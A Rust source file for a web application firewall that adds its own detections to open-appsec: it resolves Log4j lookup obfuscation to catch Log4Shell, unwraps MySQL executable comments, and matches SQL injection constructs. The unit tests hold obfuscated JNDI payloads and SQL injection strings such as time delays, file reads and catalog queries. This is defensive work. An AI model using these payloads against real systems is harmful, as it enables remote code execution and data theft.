//! Detections of our own, added to what open-appsec's model finds. Each covers
//! a kind of attack the model is known to score too low, and each was measured
//! against recorded ordinary traffic before it was added: a detection that
//! raised false alarms there does not belong here.
//!
//! - Log4Shell (CVE-2021-44228) hidden behind Log4j's own lookup syntax:
//!   `${${lower:j}ndi:...}`, `${${::-j}${::-n}di:...}`, `${${env:X:-j}ndi:...}`.
//!   Log4j resolves those lookups before it acts, so they are resolved here the
//!   same way and the result is looked at.
//! - MySQL executable comments, `/*!50000select*/`: MySQL runs what is inside,
//!   so the markers are dropped and the value is scanned again.
//! - SQL constructs that ordinary text practically never contains: server
//!   variables, time-delay and file functions with their arguments, system
//!   catalogs, and a quote closed and followed by a comment.

use crate::regex::Single;
use std::sync::LazyLock;

/// Lookups resolved before giving up: a real payload needs a handful.
const MAX_LOOKUPS: usize = 256;

/// Whether `value` asks Log4j to look something up over JNDI, once Log4j's
/// own lookups in it are resolved.
pub fn log4shell(value: &[u8]) -> bool {
    if !value.windows(2).any(|w| w == b"${") {
        return false;
    }
    let mut text = value.to_ascii_lowercase();
    for _ in 0..MAX_LOOKUPS {
        if text.windows(7).any(|w| w == b"${jndi:") {
            return true;
        }
        // the innermost lookup: a `${` with no `${` or `}` before its `}`
        let Some(open) = innermost(&text) else {
            return false;
        };
        let close = open + 2 + text[open + 2..].iter().position(|c| *c == b'}').expect("innermost has a close");
        let body = &text[open + 2..close];
        let value: Vec<u8> = if let Some(at) = body.windows(2).position(|w| w == b":-") {
            // `${anything:-default}`: unknown names resolve to their default
            body[at + 2..].to_vec()
        } else if let Some(rest) = body.strip_prefix(b"lower:").or_else(|| body.strip_prefix(b"upper:")) {
            rest.to_vec()
        } else if body.starts_with(b"jndi:") {
            return true;
        } else {
            // `${env:USER}` and the like: a value the attacker does not control
            b"x".to_vec()
        };
        text.splice(open..=close, value);
    }
    false
}

/// Start of the innermost `${...}`.
fn innermost(text: &[u8]) -> Option<usize> {
    let mut open = None;
    let mut i = 0;
    while i + 1 < text.len() {
        if text[i] == b'$' && text[i + 1] == b'{' {
            open = Some(i);
            i += 2;
            continue;
        }
        if text[i] == b'}' && open.is_some() {
            return open;
        }
        i += 1;
    }
    None
}

/// `/*!50000select*/` as MySQL reads it: the markers gone, the content kept.
/// `None` if there is no such comment.
pub fn unwrap_mysql_comments(value: &[u8]) -> Option<Vec<u8>> {
    static COMMENT: LazyLock<Single> = LazyLock::new(|| Single::new(r"/\*!\d{0,6}|\*/").expect("built-in expression compiles"));
    if !value.windows(3).any(|w| w == b"/*!") {
        return None;
    }
    // a space where the markers were, as the comment separated words
    Some(COMMENT.sub(value, b" "))
}

/// The SQL construct in `value`, if it holds one of those ordinary text does not.
pub fn sql_construct(value: &[u8]) -> Option<&'static str> {
    // Cheap test first: every construct holds one of these characters
    if !value.iter().any(|c| matches!(c, b'@' | b'(' | b'.' | b'\'' | b'"' | b'#' | b'-')) {
        return None;
    }
    static CONSTRUCTS: LazyLock<Vec<(&'static str, Single)>> = LazyLock::new(|| {
        [
            // server variables: @@version, @@servername, @@datadir ...
            ("sql_server_variable", r"(?i)@@(?:version|servername|hostname|datadir|basedir|microsoftversion|language|spid)\b"),
            // time delays, with the arguments that make them one
            ("sql_time_delay", r"(?i)\b(?:pg_sleep|sleep)\s*\(\s*\d+(?:\.\d+)?\s*\)|\bbenchmark\s*\(\s*\d+\s*,|\bwaitfor\s+delay\s+'|\bdbms_pipe\s*\.\s*receive_message\s*\(|\brandomblob\s*\(\s*\d"),
            // reading files and settings of the server
            ("sql_server_access", r"(?i)\bload_file\s*\(|\bcurrent_setting\s*\(\s*'|\bxp_cmdshell\b|\binto\s+(?:out|dump)file\s+'"),
            // system catalogs
            ("sql_catalog", r"(?i)\binformation_schema\s*\.\s*(?:tables|columns|schemata)\b|\bsysibm\s*\.\s*sys\w+|\bpg_catalog\s*\.\s*pg_\w+|\bsys\s*\.\s*(?:objects|tables|columns|databases)\b"),
            // a value ended early by a quote, the rest of the statement commented away
            ("sql_quote_comment", r#"^[\w.@-]{0,64}['"]\s*(?:--|#)"#),
        ]
        .into_iter()
        .map(|(name, pattern)| (name, Single::new(pattern).expect("built-in expression compiles")))
        .collect()
    });
    CONSTRUCTS.iter().find(|(_, re)| re.has_match(value)).map(|(name, _)| *name)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn log4j_lookups_are_resolved() {
        for payload in [
            "${jndi:ldap://x/a}",
            "${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://x/z}",
            "${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://x/poc}",
            "${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-:}//x/a}",
            "${j${${:-l}${:-o}${:-w}${:-e}${:-r}:n}di:ldap://x/z}",
            "${jnd${sys:SYS_NAME:-i}:ldap://x/z}",
            "${j${k8s:k5:-ND}i${sd:k5:-:}ldap://x:1389/o}",
            "${${what:ever:-j}${some:thing:-n}${other:thing:-d}${and:last:-i}:ldap://x/z}",
            "${${::-j}ndi:dns://${env:USERNAME}.x}",
        ] {
            assert!(log4shell(payload.as_bytes()), "{payload}");
        }
        for ordinary in ["price ${amount}", "${user.name} wrote", "${a:-b}", "$5 {not a lookup}", "jndi is a Java API", "{\"a\":\"${x}\"}"] {
            assert!(!log4shell(ordinary.as_bytes()), "{ordinary}");
        }
        // a lookup nested without end does not loop
        assert!(!log4shell("${${${${${${${${".as_bytes()));
    }

    #[test]
    fn mysql_comments() {
        assert_eq!(unwrap_mysql_comments(b"(/*!12345sELecT*/(@)from x)").as_deref(), Some(&b"( sELecT (@)from x)"[..]));
        assert_eq!(unwrap_mysql_comments(b"a /* plain comment */ b"), None);
    }

    #[test]
    fn sql_constructs() {
        for (value, name) in [
            ("select @@version", "sql_server_variable"),
            ("pg_SLEEP(5)#", "sql_time_delay"),
            ("1 AND SLEEP(5)", "sql_time_delay"),
            ("+benchmark(3200,SHA1(1))+'", "sql_time_delay"),
            (" AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)", "sql_time_delay"),
            ("RANDOMBLOB(1000000000/2)", "sql_time_delay"),
            ("select current_setting('data_directory');", "sql_server_access"),
            ("select load_file(0x2f)", "sql_server_access"),
            ("1 AND SELECT SUBSTR(table_name,1,1) FROM information_schema.tables > 'A'", "sql_catalog"),
            ("select name from sysibm.syscolumns;", "sql_catalog"),
            ("admin\" --", "sql_quote_comment"),
            ("admin' #", "sql_quote_comment"),
        ] {
            assert_eq!(sql_construct(value.as_bytes()), Some(name), "{value}");
        }
        for ordinary in [
            "jane.doe@example.com",
            "I'll sleep(ish) at 10",
            "Benchmark results 2024",
            "see section 4.2 - details",
            "#hashtag and @mention",
            "He said \"hi\" -- then left",
            "information_schema is a word",
            "it's",
        ] {
            assert_eq!(sql_construct(ordinary.as_bytes()), None, "{ordinary}");
        }
    }
}
